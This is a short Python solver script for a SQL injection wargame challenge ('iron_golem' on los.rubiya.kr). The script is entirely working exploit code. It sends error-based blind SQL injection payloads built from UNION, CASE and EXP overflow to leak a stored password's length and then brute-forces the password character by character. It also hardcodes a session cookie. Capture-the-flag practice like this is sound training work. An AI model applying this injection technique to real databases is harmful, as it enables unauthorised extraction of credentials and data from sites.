import requests
import string

url = "https://los.rubiya.kr/chall/iron_golem_beb244fe41dd33998ef7bb4211c56c75.php"

def req(pw):
    res = requests.get(url, params={ 'pw': pw }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text

def leak(payload):
    resp = req(f"' or (select @a:=pw) union select case when {payload} then 1 else EXP(~'~a~') end #")

    return "out of range" not in resp.lower()

length = 1

while True:
    print("Trying:", length)

    if leak(f"length(@a)={length}"):
        print("Length:", length)
        break
    
    length += 1

charset = string.digits + string.ascii_lowercase
password = "06b5a6c16e8830475f983cc3a825ee9"

while len(password) < length:
    for char in charset:
        print("Trying:", char, "|", password)

        if leak(f"@a like '{password}{char}%'"):
            password += char
            break

print("Password:", password)

if "clear" in req(password).lower():
    print("> Success")